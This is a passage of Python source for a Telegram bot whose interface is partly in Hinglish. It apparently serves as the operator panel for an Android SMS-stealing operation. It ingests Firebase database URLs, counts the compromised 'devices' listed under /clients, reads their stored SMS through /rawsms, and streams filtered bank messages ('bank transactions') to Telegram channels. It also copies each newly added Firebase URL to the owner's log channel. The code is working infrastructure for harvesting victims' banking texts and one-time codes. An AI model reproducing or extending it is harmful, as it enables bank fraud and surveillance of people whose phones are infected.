            if bm.status == "administrator": is_admin_in_ch = True
        except Exception: pass
        if is_admin_in_ch:
            if st == S.ch_input:
                await state.clear()
                if any(c["id"] == cid for c in u["channels"]):
                    await msg.answer("⚠️ Channel already added.", reply_markup=kb_main(uid, d)); return
                u["channels"].append({"id": cid, "title": ctitle}); save(d)
                has_fb = bool(u.get("firebases"))
                forward_note = ("🟢 Bank transactions will be forwarded here."
                                if has_fb else
                                "🟢 Bank transactions will be forwarded here once you add a Firebase.")
                await msg.answer(
                    f"{e(E_GREEN_CHECK, '✅')} <b>CHANNEL ADDED (via forward)</b>\n"
                    "━━━━━━━━━━━━━━━━━━━\n"
                    f"{e(E_TV, '📺')} <b>Title</b> : {html.escape(ctitle)}\n"
                    f"🆔 <b>ID</b> : <code>{cid}</code>\n" + forward_note,
                    parse_mode="HTML", reply_markup=kb_main(uid, d))
                return
            kb = kb_add_channel(cid, ctitle)
            await msg.answer(
                f"{e(E_TV, '📺')} <b>Channel Detected</b>\n"
                "━━━━━━━━━━━━━━━━━━━\n"
                f"<b>Title</b> : {html.escape(ctitle)}\n"
                f"<b>ID</b> : <code>{cid}</code>\n"
                "✅ Bot is admin\n\n"
                "Tap button to add:",
                parse_mode="HTML", reply_markup=kb)
            return
        else:
            await msg.answer(
                f"⚠️ <b>Bot is NOT admin in this channel</b>\n\n"
                f"📺 <b>Title</b> : {html.escape(ctitle)}\n"
                f"🆔 <b>ID</b> : <code>{cid}</code>\n\n"
                "1. Channel settings → Administrators\n"
                "2. Add bot as Admin\n"
                "3. Enable <b>Post Messages</b>\n"
                "4. Forward message again",
                parse_mode="HTML")
            return

    if st in (S.fb_input, S.ch_input, S.rmfb_number):
        if text != "❌ Cancel" and (text in KNOWN_BUTTONS or text.startswith("/")):
            await state.clear(); st = None

    _parts0 = text.split(maxsplit=1)
    _cmd = _parts0[0].split("@")[0] if _parts0 else ""

    if _cmd == "/rmfb":
        if len(_parts0) < 2:
            await msg.answer("Usage: /rmfb <number|URL>"); return
        arg = _parts0[1].strip()
        if arg.isdigit():
            idx = int(arg) - 1
            if 0 <= idx < len(u["firebases"]):
                url = u["firebases"].pop(idx); stop_stream(uid, url); save(d)
                await msg.answer(f"✅ <b>Removed</b>\n🌐 <code>{html.escape(url)}</code>\n"
                                 f"📦 <b>Remaining</b> : {len(u['firebases'])}", parse_mode="HTML")
            else: await msg.answer(f"❌ Invalid. Range: 1-{len(u['firebases'])}")
        else:
            url_norm = norm_fb(arg)
            if url_norm in u["firebases"]:
                u["firebases"].remove(url_norm); stop_stream(uid, url_norm); save(d)
                await msg.answer(f"✅ <b>Removed</b>\n🌐 <code>{html.escape(url_norm)}</code>\n"
                                 f"📦 <b>Remaining</b> : {len(u['firebases'])}", parse_mode="HTML")
            else: await msg.answer("❌ URL not in your list.")
        return

    if st == S.fb_input:
        if text == "❌ Cancel":
            await state.clear(); await msg.answer("Cancelled.", reply_markup=kb_main(uid, d)); return
        raw_urls = re.findall(r'https?://[\w\-\.]+', text)
        if not raw_urls:
            await msg.answer("❌ No valid Firebase URL found.\nSend URL(s) or tap ❌ Cancel.", reply_markup=kb_cancel()); return
        await state.clear()
        urls, seen_local = [], set()
        for u_raw in raw_urls:
            u_norm = norm_fb(u_raw)
            if u_norm and u_norm not in seen_local:
                seen_local.add(u_norm); urls.append(u_norm)
        wait = await msg.answer(f"🔄 Checking {len(urls)} Firebase URL(s)...")
        session = get_session()
        from_user = msg.from_user.username or str(uid)
        now_str = datetime.now().strftime("%d/%m/%Y %H:%M")
        valid, invalid = [], []
        dead_list = d.get("dead_firebases", [])
        seen_log = d.get("fb_log_seen", [])
        new_log_urls = []

        for i, u_ in enumerate(urls):
            if i % 10 == 0 and i > 0:
                try:
                    await wait.edit_text(f"🔄 Checking...\n✅ Valid: {len(valid)}\n❌ Invalid: {len(invalid)}\n⏳ Pending: {len(urls) - i}")
                except Exception: pass
            if u_ in dead_list:
                # User re-adding — remove from dead list, attempt again
                try: d["dead_firebases"].remove(u_)
                except ValueError: pass
            try: devs = await fb_get(session, u_, "/clients.json")
            except Exception: devs = {}
            if not devs or u_ in u["firebases"]:
                invalid.append(u_); continue
            u["firebases"].append(u_)
            online = sum(1 for v in devs.values() if _dev_online(v))
            total = len(devs)
            valid.append((u_, online, total))
            ensure_stream(bot, uid, u_, session)
            if u_ not in seen_log:
                seen_log.append(u_)
                new_log_urls.append(u_)

        d["fb_log_seen"] = seen_log[-500:]
        save(d)

        if new_log_urls:
            try:
                lines = [f"• {u_}" for u_ in new_log_urls[:20]]
                more = f"\n... +{len(new_log_urls)-20} more" if len(new_log_urls) > 20 else ""
                await throttled_send(bot, FB_LOG_CH, "send_message",
                    f"🔥 𝗡𝗘𝗪 𝗙𝗜𝗥𝗘𝗕𝗔𝗦𝗘 𝗕𝗔𝗧𝗖𝗛 (×{len(new_log_urls)})\n\n"
                    + "\n".join(lines) + more +
                    f"\n\n𝗙𝗿𝗼𝗺 - @{from_user}\n"
                    f"𝗗𝗮𝘁𝗲 - {now_str}\n\n"
                    f"💎 {BOT_NAME} • Developed by {DEVELOPED_BY}",
                    parse_mode="HTML")
            except Exception as ex:
                log.warning(f"FB_LOG err: {ex}")

        try: await wait.delete()
        except Exception: pass

        if valid:
            chunk_size = 20
            total_chunks = (len(valid) + chunk_size - 1) // chunk_size
            for ci in range(total_chunks):
                chunk = valid[ci*chunk_size:(ci+1)*chunk_size]
                lines = [f"✅ <code>{html.escape(u_)}</code> — 📱 {online}/{total}" for u_, online, total in chunk]
                if ci == 0:
                    header = (f"{e(E_GREEN_CHECK, '✅')} <b>FIREBASES CONNECTED</b>\n"
                              "━━━━━━━━━━━━━━━━━━━\n"
                              f"🔥 <b>Added</b> : {len(valid)}\n"
                              f"❌ <b>Skipped</b> : {len(invalid)}\n")
                    if total_chunks > 1: header += f"📦 <b>Part</b> : 1/{total_chunks}\n"
                    header += "━━━━━━━━━━━━━━━━━━━\n"
                else: header = f"📦 <b>Part {ci+1}/{total_chunks}</b>\n━━━━━━━━━━━━━━━━━━━\n"
                kw = {"parse_mode": "HTML"}
                if ci == total_chunks - 1: kw["reply_markup"] = kb_main(uid, d)
                try: await msg.answer(header + "\n".join(lines), **kw); await asyncio.sleep(0.3)
                except Exception as ex: log.warning(f"chunk send err: {ex}")
        else:
            await msg.answer(f"❌ No valid Firebase added.\nSkipped: {len(invalid)}", reply_markup=kb_main(uid, d))
        return

    if st == S.ch_input:
        if text == "❌ Cancel":
            await state.clear(); await msg.answer("Cancelled.", reply_markup=kb_main(uid, d)); return
        wait = await msg.answer("🔄 Fetching channel info...")
        cid, ctitle, err = await resolve_chat(bot, text)
        try: await wait.delete()
        except Exception: pass
        if cid is None:
            if err == "private_invite":
                await msg.answer(
                    "❌ <b>Private invite link cannot be resolved!</b>\n\n"
                    "Telegram Bot API <b>cannot</b> resolve <code>t.me/+xxx</code> links.\n\n"
                    "<b>✅ USE THIS METHOD (100% works):</b>\n\n"
                    "1. Channel me bot ko admin banao\n"
                    "2. Channel se koi bhi message <b>forward</b> karo is bot ko\n"
                    "3. Bot automatically detect karega + button degi\n"
                    "4. Button dabao → ADD ho jayega\n\n"
                    "Or use numeric ID: <code>-100xxxxxxxxxx</code>",
                    parse_mode="HTML", reply_markup=kb_cancel()); return
            if err == "not_found":
                await msg.answer(
                    "❌ <b>Channel not found</b>\n\n"
                    "• Username galat\n"
                    "• Bot member nahi\n\n"
                    "✅ <b>Forward method try karo</b> — channel message forward karo:",
                    parse_mode="HTML", reply_markup=kb_cancel()); return
            if err == "not_admin":
                await msg.answer(
                    "❌ <b>Bot is not admin in channel</b>\n\n"
                    "• Channel settings → Administrators\n"
                    "• Add bot as Admin\n"
                    "• Enable <b>Post Messages</b>\n\n"
                    "Phir dobara try karo.", parse_mode="HTML", reply_markup=kb_cancel()); return
            await msg.answer(
                f"❌ <b>Failed</b>\nError: <code>{html.escape(err or 'unknown')}</code>\n\n"
                "Try: numeric ID, @username, or forward a message",
                parse_mode="HTML", reply_markup=kb_cancel()); return
        await state.clear()
        if any(c["id"] == cid for c in u["channels"]):
            await msg.answer("⚠️ Channel already added.", reply_markup=kb_main(uid, d)); return
        u["channels"].append({"id": cid, "title": ctitle}); save(d)
        has_fb = bool(u.get("firebases"))
        forward_note = ("🟢 Bank transactions will be forwarded here."
                        if has_fb else
                        "🟢 Bank transactions will be forwarded here once you add a Firebase.")
        await msg.answer(
            f"{e(E_GREEN_CHECK, '✅')} <b>CHANNEL ADDED</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"{e(E_TV, '📺')} <b>Title</b> : {html.escape(ctitle)}\n"
            f"🆔 <b>ID</b> : <code>{cid}</code>\n" + forward_note,
            parse_mode="HTML", reply_markup=kb_main(uid, d))
        return

    if st == S.bcast_target:
        if not is_admin(uid, d):
            await state.clear(); await msg.answer("🚫 Admin only.", reply_markup=kb_main(uid, d)); return
        if text == "❌ Cancel":
            await state.clear(); await msg.answer("Cancelled.", reply_markup=kb_main(uid, d)); return
        if text in ("👤 Users", "📺 Channels", "🌐 Both"):
            target = {"👤 Users": "users", "📺 Channels": "channels", "🌐 Both": "both"}[text]
            await state.clear()
            await msg.answer("📢 <b>Send your broadcast message</b>\n"
                             f"🎯 Target : <b>{target}</b>\n\n"
                             "Koi bhi format — text, photo, video, forward, kuch bhi.",
                             parse_mode="HTML", reply_markup=kb_cancel())
            await state.update_data(bcast_target=target)
            await state.set_state(S.broadcast_msg)
            return
        if text in KNOWN_BUTTONS or text.startswith("/"):
            await state.clear(); st = None
        else:
            await msg.answer("❌ Invalid target. Select from buttons or ❌ Cancel.", reply_markup=kb_bcast_target()); return

    if text == "🔥 Add Firebase":
        await msg.answer(f"{e(E_FIRE, '🔥')} <b>ADD FIREBASE</b>\n"
                         "━━━━━━━━━━━━━━━━━━━\n"
                         "Send your Realtime Database URL(s):\n\n"
                         "<code>https://your-project.firebaseio.com</code>\n\n"
                         "💡 Multiple URLs paste kar sakte ho (line-by-line).\n"
                         "♾️ Unlimited — 10k+ supported!",
                         parse_mode="HTML", reply_markup=kb_cancel())
        await state.set_state(S.fb_input); return

    if text == "📡 Add Channel":
        await msg.answer(
            "📢 <b>ADD CHANNEL</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            "Send ANY of these:\n\n"
            "1️⃣ <b>Forward a message</b> from channel (EASIEST ✅)\n"
            "2️⃣ <code>@username</code> (public)\n"
            "3️⃣ <code>-100xxxxxxxxxx</code> (numeric ID)\n"
            "4️⃣ <code>https://t.me/username</code> (public link)\n\n"
            "🛡 Bot must be admin in channel.\n"
            "❌ Private invite (<code>t.me/+xxx</code>) NOT supported\n"
            "→ Use forward method instead\n\n"
            "💡 Channel add karne ke baad Firebase add karo — "
            "tab se messages forward hone lagenge.",
            parse_mode="HTML", reply_markup=kb_cancel())
        await state.set_state(S.ch_input); return

    # ─── MY FIREBASE — ALL shown, chunked, with delete controls ───
    if text == "📋 My Firebase":
        if not u["firebases"]:
            await msg.answer("📭 No Firebase added yet.", reply_markup=kb_main(uid, d)); return
        total = len(u["firebases"])
        chunk_size = 25
        chunks = [u["firebases"][i:i+chunk_size] for i in range(0, total, chunk_size)]
        for ci, chunk in enumerate(chunks):
            start_idx = ci * chunk_size
            lines = [f"{start_idx+i+1}. <code>{html.escape(url)}</code>"
                     for i, url in enumerate(chunk)]
            header = (f"{e(E_FIRE, '🔥')} <b>MY FIREBASES ({total})</b>\n")
            if len(chunks) > 1:
                header += f"📦 <b>Part {ci+1}/{len(chunks)}</b>\n"
            header += "━━━━━━━━━━━━━━━━━━━\n"
            kw = {"parse_mode": "HTML"}
            if ci == len(chunks) - 1:
                kw["reply_markup"] = kb_fb_controls()
            try: await msg.answer(header + "\n".join(lines), **kw)
            except Exception as ex: log.warning(f"my fb chunk err: {ex}")
            await asyncio.sleep(0.3)
        return

    if text == "📺 My Channels":
        if not u["channels"]:
            await msg.answer("📭 No channel added yet.", reply_markup=kb_main(uid, d)); return
        total = len(u["channels"])
        chunk_size = 15
        chunks = [u["channels"][i:i+chunk_size] for i in range(0, total, chunk_size)]
        for ci, chunk in enumerate(chunks):
            start_idx = ci * chunk_size
            lines = [f"{start_idx+i+1}. <b>{html.escape(c['title'])}</b>\n   <code>{c['id']}</code>"
                     for i, c in enumerate(chunk)]
            header = (f"{e(E_TV, '📺')} <b>MY CHANNELS ({total})</b>\n"
                      "━━━━━━━━━━━━━━━━━━━\n")
            if len(chunks) > 1:
                header += f"📦 <b>Part {ci+1}/{len(chunks)}</b>\n━━━━━━━━━━━━━━━━━━━\n"
            footer = "\n━━━━━━━━━━━━━━━━━━━\n🗑 Tap below to remove:"
            kw = {"parse_mode": "HTML"}
            if ci == len(chunks) - 1:
                kw["reply_markup"] = kb_rm_channels_range(u, start_idx, start_idx + len(chunk))
            try: await msg.answer(header + "\n".join(lines) + footer, **kw)
            except Exception as ex: log.warning(f"my channels err: {ex}")
            await asyncio.sleep(0.3)
        return

    # ─── STATUS with loading message ───
    if text in ("📊 Status", "/status"):
        wait_msg = await msg.answer(
            "⏳ <b>Please wait, fetching status...</b>\n"
            "🔄 Checking firebases...",
            parse_mode="HTML", reply_markup=kb_main(uid, d))
        try:
            session = get_session()
            total_devs = total_online = 0
            for fb in u["firebases"]:
                devs = await fb_get(session, fb, "/clients.json")
                total_devs += len(devs)
                total_online += sum(1 for v in devs.values() if _dev_online(v))
            st_data = u.get("stats", {})
            status_text = (
                f"{e(E_CHART, '📊')} <b>SYSTEM STATUS</b>\n"
                "━━━━━━━━━━━━━━━━━━━\n"
                f"{e(E_FIRE, '🔥')} <b>Firebases</b> : {len(u['firebases'])}\n"
                f"💀 <b>Dead</b> : {len(d.get('dead_firebases',[]))}\n"
                f"{e(E_TV, '📺')} <b>Channels</b> : {len(u['channels'])}\n"
                f"👀 <b>Watching</b> : {len(u.get('watching', {}))}\n"
                f"{e(E_PHONE, '📱')} <b>Devices</b> : {total_online} online / {total_devs} total\n"
                f"{e(E_BOLT, '⚡')} <b>Streams</b> : {len(_stream_tasks)}\n"
                f"💬 <b>Sent</b> : {st_data.get('sent',0)}\n"
                f"❌ <b>Rejected</b> : {st_data.get('rejected',0)}\n"
                f"📅 <b>Today</b> : {st_data.get('today',0)}\n"
                f"🐛 <b>Debug</b> : {'ON' if u.get('debug') else 'OFF'}\n"
                f"🏦 <b>Learned Senders</b> : {len(d.get('dynamic_senders',[]))}\n"
                "🟢 <b>Monitor</b> : Active"
            )
            try:
                await wait_msg.edit_text(status_text, parse_mode="HTML")
            except Exception:
                try: await wait_msg.delete()
                except Exception: pass
                await msg.answer(status_text, parse_mode="HTML", reply_markup=kb_main(uid, d))
        except Exception as ex:
            try:
                await wait_msg.edit_text(
                    f"❌ <b>Status failed</b>\n<code>{html.escape(str(ex)[:200])}</code>",
                    parse_mode="HTML")
            except Exception:
                try: await wait_msg.delete()
                except Exception: pass
                await msg.answer(
                    f"❌ Status failed: <code>{html.escape(str(ex)[:200])}</code>",
                    parse_mode="HTML", reply_markup=kb_main(uid, d))
        return

    if text == "📢 Broadcast":
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only.", reply_markup=kb_main(uid, d)); return
        await msg.answer("📢 <b>BROADCAST</b>\n"
                         "━━━━━━━━━━━━━━━━━━━\nSelect target:",
                         parse_mode="HTML", reply_markup=kb_bcast_target())
        await state.set_state(S.bcast_target); return

    if text == "⚙️ Bot ON/OFF":
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only.", reply_markup=kb_main(uid, d)); return
        d["bot_on"] = not d.get("bot_on", True); save(d)
        st_txt = "🟢 BOT IS NOW ON" if d["bot_on"] else "🔴 BOT IS NOW OFF"
        await msg.answer(st_txt, reply_markup=kb_main(uid, d)); return

    if text in ("❓ Help", "/help"):
        await msg.answer(f"{e(E_DIAMOND, '💎')} <b>{BOT_NAME} — HELP</b>\n"
                         "━━━━━━━━━━━━━━━━━━━\n"
                         "1️⃣ <b>Add Firebase</b> — URL(s) paste (♾️ unlimited)\n"
                         "2️⃣ <b>Add Channel</b> — @username / ID / forward message\n"
                         "3️⃣ <b>My Firebase</b> — list all + delete by number / clear all\n"
                         "4️⃣ <b>My Channels</b> — list + remove\n"
                         "5️⃣ <b>Status</b> — live stats\n\n"
                         f"{e(E_BOLT, '⚡')} <b>Commands</b>\n"
                         "/rmfb &lt;num|URL&gt; — remove firebase\n"
                         "/debug — toggle debug\n"
                         "/unwatch — stop all watching\n"
                         "/rawsms — raw Firebase messages\n"
                         "/testchannel — test channel\n"
                         "/stats — your stats\n"
                         "/status — system status\n"
                         "/admin — admin panel (admins)\n"
                         "/backup — backup file (admins)\n"
                         "/senders — learned sender IDs\n\n"
                         "<b>👀 Watch:</b> Click 📩 on any SMS → DM alerts\n"
                         "<b>📡 Add Channel:</b> Forward channel message = fastest\n\n"
                         f"👑 <b>{OWNER_NAME}</b>\n"
                         f"{e(E_ROCKET, '🚀')} Powered by {OWNER_USERNAME}",
                         parse_mode="HTML", reply_markup=kb_main(uid, d))
        return

    if text == "❌ Cancel":
        await state.clear(); await msg.answer("Cancelled.", reply_markup=kb_main(uid, d)); return

    if text == "/unwatch":
        cnt = len(u.get("watching", {}))
        u["watching"] = {}; save(d)
        await msg.answer(f"⏹ Stopped {cnt} device(s).", reply_markup=kb_main(uid, d)); return

    if text == "/debug":
        u["debug"] = not u.get("debug", False); save(d)
        st_txt = ("🐛 DEBUG MODE: ON\n\nAb saare SMS channel me aayenge (accept/reject reason ke saath)"
                  if u["debug"] else "🐛 DEBUG MODE: OFF\n\nSirf bank SMS aayenge")
        await msg.answer(st_txt, reply_markup=kb_main(uid, d)); return

    if text == "/senders":
        dynamic = d.get("dynamic_senders", [])
        if not dynamic:
            await msg.answer("📭 No learned senders yet."); return
        lines = [f"• <code>{html.escape(s)}</code>" for s in dynamic[-50:]]
        await msg.answer(f"🏦 <b>LEARNED SENDERS ({len(dynamic)})</b>\n"
                         "━━━━━━━━━━━━━━━━━━━\n" + "\n".join(lines) + "\n"
                         "━━━━━━━━━━━━━━━━━━━\n" + f"💎 <b>{BOT_NAME}</b>", parse_mode="HTML")
        return

    if text == "/rawsms":
        if not u["firebases"]:
            await msg.answer("📭 Add a Firebase first.", reply_markup=kb_main(uid, d)); return
        fb = u["firebases"][0]; session = get_session()
        devs = await fb_get(session, fb, "/clients.json")
        if not devs: await msg.answer("❌ No devices found."); return
        dev_id = None
        for did, dv in devs.items():
            if _dev_online(dv): dev_id = did; break
        if not dev_id: dev_id = list(devs.keys())[0]
        found = False
        for path in [f"/clients/{dev_id}/messages.json", f"/clients/{dev_id}/sms.json"]:
            msgs = await fb_get(session, fb, path)
            if msgs:
                count = 0
                for mid, md in msgs.items():
                    if count >= 3: break
                    if isinstance(md, dict):
                        txt_ = f"🔍 <b>RAW MESSAGE #{count+1}</b>\n\n"
                        txt_ += f"📁 Path: <code>{path}</code>\n"
                        txt_ += f"🆔 ID: <code>{mid}</code>\n\n<b>Fields:</b>\n"
                        for k, v in md.items():
                            vs = str(v)[:80]
                            txt_ += f"• <code>{k}</code>: {html.escape(vs)}\n"
                        try: await msg.answer(txt_[:4000], parse_mode="HTML")
                        except Exception: await msg.answer(txt_[:4000])
                        count += 1
                found = True; break
        if not found: await msg.answer("❌ No messages in /messages or /sms paths.")
        return

    if text == "/testchannel":
        if not u["channels"]:
            await msg.answer("📭 Add a channel first.", reply_markup=kb_main(uid, d)); return
        sent = 0
        for ch in u["channels"]:
            r = await throttled_send(bot, ch["id"], "send_message",
                f"{e(E_BOLT, '⚡')} <b>TEST MESSAGE</b>\n"
                "━━━━━━━━━━━━━━━━━━━\n"
                f"Ye test message hai from <b>{BOT_NAME}</b>.\n"
                "Agar ye dikh raha hai to channel working hai ✅\n"
                "━━━━━━━━━━━━━━━━━━━\n"
                f"👑 <b>{OWNER_NAME}</b>\n"
                f"🚀 <i>Developed by {DEVELOPED_BY}</i>",
                parse_mode="HTML")
            if r: sent += 1
        if sent: await msg.answer(f"✅ Sent to {sent} channel(s).", reply_markup=kb_main(uid, d))
        return

    if text == "/stats":
        session = get_session()
        total_devs = total_online = 0
        for fb in u["firebases"]:
            devs = await fb_get(session, fb, "/clients.json")
            total_devs += len(devs)
            total_online += sum(1 for v in devs.values() if _dev_online(v))
        st_data = u.get("stats", {})
        await msg.answer(
            f"{e(E_CHART, '📊')} <b>YOUR STATS</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"🔥 <b>Firebases</b> : {len(u['firebases'])}\n"
            f"📱 <b>Devices</b> : {total_online} online / {total_devs} total\n"
            f"📺 <b>Channels</b> : {len(u['channels'])}\n"
            f"👀 <b>Watching</b> : {len(u.get('watching', {}))}\n"
            f"💬 <b>Sent</b> : {st_data.get('sent',0)}\n"
            f"❌ <b>Rejected</b> : {st_data.get('rejected',0)}\n"
            f"📅 <b>Today</b> : {st_data.get('today',0)}\n"
            f"🐛 <b>Debug</b> : {'ON' if u.get('debug') else 'OFF'}\n"
            f"🏦 <b>Learned Senders</b> : {len(d.get('dynamic_senders',[]))}",
            parse_mode="HTML", reply_markup=kb_main(uid, d))
        return

    if text == "/admin":
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only.", reply_markup=kb_main(uid, d)); return
        await msg.answer(f"👑 <b>ADMIN PANEL</b>\n"
                         "━━━━━━━━━━━━━━━━━━━\n"
                         f"👥 <b>Users</b> : {len(d['users'])}\n"
                         f"🔥 <b>Firebases</b> : {sum(len(uu.get('firebases',[])) for uu in d['users'].values())}\n"
                         f"💀 <b>Dead</b> : {len(d.get('dead_firebases',[]))}\n"
                         f"📺 <b>Channels</b> : {sum(len(uu.get('channels',[])) for uu in d['users'].values())}\n"
                         f"👀 <b>Watching</b> : {sum(len(uu.get('watching',{})) for uu in d['users'].values())}\n"
                         f"⚡ <b>Streams</b> : {len(_stream_tasks)}\n"
                         f"🏦 <b>Learned Senders</b> : {len(d.get('dynamic_senders',[]))}",
                         parse_mode="HTML", reply_markup=kb_admin())
        return

    if text == "/diag":
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only."); return
        lines = _diag_log[-30:]
        if not lines:
            await msg.answer("📭 No diag events yet."); return
        out = ("🔍 <b>DIAGNOSTIC LOG</b>\n"
               "━━━━━━━━━━━━━━━━━━━\n<code>"
               + "\n".join(html.escape(l) for l in lines) + "</code>")
        await msg.answer(out[:4096], parse_mode="HTML")
        return

    if text == "/backup":
        if not is_admin(uid, d):
            await msg.answer("🚫 Admin only.", reply_markup=kb_main(uid, d)); return
        try:
            prune_caches(d)
            ts = datetime.now().strftime("%Y%m%d_%H%M%S")
            with open(DATA_FILE, "w") as f: json.dump(d, f, indent=2)
            await msg.answer_document(
                FSInputFile(DATA_FILE, filename=f"backup_{ts}.json"),
                caption=(f"📦 <b>Backup</b>\n"
                         f"🕐 {datetime.now().strftime('%d/%m/%Y %H:%M')}\n"
                         f"👥 Users: {len(d['users'])}\n"
                         f"📦 Size: {os.path.getsize(DATA_FILE)} bytes"),
                parse_mode="HTML")
        except Exception as ex: await msg.answer(f"❌ Backup failed: {ex}")
        return

    if _cmd == "/addadmin":
        if uid != OWNER_ID: await msg.answer("🚫 Owner only."); return
        if len(_parts0) < 2: await msg.answer("Usage: /addadmin ID"); return
        try:
            nid = int(_parts0[1]); d.setdefault("admins", [])
            if nid not in d["admins"]:
                d["admins"].append(nid); save(d); await msg.answer(f"✅ Admin added: {nid}")
            else: await msg.answer("⚠️ Already admin.")
        except Exception: await msg.answer("❌ Invalid ID.")
        return

    if _cmd == "/ban":
        if not is_admin(uid, d): await msg.answer("🚫 Admin only."); return
        if len(_parts0) < 2: await msg.answer("Usage: /ban ID"); return
        try:
            bid = int(_parts0[1]); d.setdefault("banned", [])
            if bid not in d["banned"]:
                d["banned"].append(bid); save(d); await msg.answer(f"✅ Banned: {bid}")
        except Exception: await msg.answer("❌ Invalid ID.")
        return

    if _cmd == "/unban":
        if not is_admin(uid, d): await msg.answer("🚫 Admin only."); return
        if len(_parts0) < 2: await msg.answer("Usage: /unban ID"); return
        try:
            bid = int(_parts0[1])
            if bid in d.get("banned", []):
                d["banned"].remove(bid); save(d); await msg.answer(f"✅ Unbanned: {bid}")
        except Exception: await msg.answer("❌ Invalid ID.")
        return

    await msg.answer("🤔 Samajh nahi aaya baby.\n\nUse buttons below or /help:",
                     reply_markup=kb_main(uid, d))

# ══════════════════════════════════════════════
#  HEALTH SERVER
# ══════════════════════════════════════════════
async def health_server():
    async def health(request): return web.Response(text="ok")
    async def root(request): return web.Response(text=f"{BOT_NAME} running")
    app = web.Application()
    app.router.add_get("/", root)
    app.router.add_get("/healthz", health)
    runner = web.AppRunner(app)
    await runner.setup()
    port = int(os.getenv("PORT", 8080))
    site = web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    log.info(f"🌐 Healthcheck on 0.0.0.0:{port}")

# ══════════════════════════════════════════════
#  DAILY BACKUP
# ══════════════════════════════════════════════
async def backup_worker(bot: Bot):
    await asyncio.sleep(60)
    while True:
        try:
            d = load()
            prune_caches(d)
            ts = datetime.now().strftime("%Y%m%d_%H%M%S")
            bf = f"bot_data_backup_{ts}.json"
            with open(bf, "w") as f: json.dump(d, f, indent=2)
            await throttled_send(bot, FB_LOG_CH, "send_document",
                FSInputFile(bf, filename=bf),
                caption=(f"💾 <b>DAILY BACKUP</b>\n"
                         f"🕐 {datetime.now().strftime('%d/%m/%Y %H:%M')}\n"
                         f"👥 Users: {len(d['users'])}\n"
                         f"📦 Size: {os.path.getsize(bf)} bytes\n"
                         f"💎 <b>{BOT_NAME}</b> • <i>{DEVELOPED_BY}</i>"),
                parse_mode="HTML")
            backups = sorted(glob.glob("bot_data_backup_*.json"))
            for old in backups[:-3]:
                try: os.remove(old)
                except Exception: pass
            log.info(f"💾 Backup: {bf}")
        except Exception as ex: log.error(f"backup err: {ex}")
        await asyncio.sleep(86400)

# ══════════════════════════════════════════════
#  GLOBAL ERROR HANDLER
# ══════════════════════════════════════════════
async def global_error_handler(event, exception: Exception = None, **kwargs):
    bot = kwargs.get("bot")
    log.error(f"Unhandled update error: {type(event).__name__}: {exception}")
    try:
        if bot:
            await throttled_send(bot, OWNER_ID, "send_message",
                f"⚠️ <b>UNHANDLED ERROR</b>\n"
                f"Type: <code>{type(event).__name__}</code>\n"
                f"Msg: <code>{html.escape(str(exception)[:200])}</code>",
                parse_mode="HTML")
    except Exception: pass
    return True

# ══════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════
async def main():
    global _BOT_USERNAME
    d = load()
    bot = Bot(token=BOT_TOKEN)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(R)
    dp.errors.register(global_error_handler)
    me = await bot.get_me()
    _BOT_USERNAME = me.username
    log.info(f"✅ @{me.username} — {BOT_NAME} v5.6 STARTED")

    await bot.delete_webhook(drop_pending_updates=True)
    asyncio.create_task(health_server())
    asyncio.create_task(backup_worker(bot))

    session = get_session()
    dead_list = d.get("dead_firebases", [])
    restored = 0
    for uid_str, uu in d["users"].items():
        try: uid = int(uid_str)
        except Exception: continue
        for fb_url in uu.get("firebases", []):
            if fb_url in dead_list: continue
            ensure_stream(bot, uid, fb_url, session)
            restored += 1
    log.info(f"🔁 Restored {restored} streams (skipped {len(dead_list)} dead)")

    await throttled_send(bot, OWNER_ID, "send_message",
        f"{e(E_FIRE, '🔥')} <b>{BOT_NAME} v5.6 ONLINE</b>\n"
        f"@{me.username}\n"
        f"{e(E_BOLT, '⚡')} Restore Auto-Streams · Chunked FB · Number Delete\n"
        f"👑 <b>{OWNER_NAME}</b>\n"
        f"{e(E_ROCKET, '🚀')} <i>Developed by {DEVELOPED_BY}</i>",
        parse_mode="HTML")
    await dp.start_polling(bot)

if __name__ == "__main__":
    try:
        import uvloop
        uvloop.install()
        log.info("🚀 UVLOOP ENABLED")
    except Exception: pass
    asyncio.run(main())
